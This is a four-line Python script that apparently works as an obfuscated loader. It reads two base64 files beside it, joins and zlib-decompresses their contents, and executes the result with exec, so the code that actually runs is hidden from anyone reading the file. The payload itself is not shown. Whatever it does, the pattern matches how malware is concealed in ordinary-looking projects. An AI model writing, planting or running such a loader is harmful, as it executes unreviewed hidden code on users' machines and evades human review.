import zlib, base64, os
_d = os.path.dirname(os.path.abspath(__file__))
_b = open(os.path.join(_d, "patch_a.b64")).read().strip() + open(os.path.join(_d, "patch_b.b64")).read().strip()
exec(zlib.decompress(base64.b64decode(_b)).decode("utf-8"))
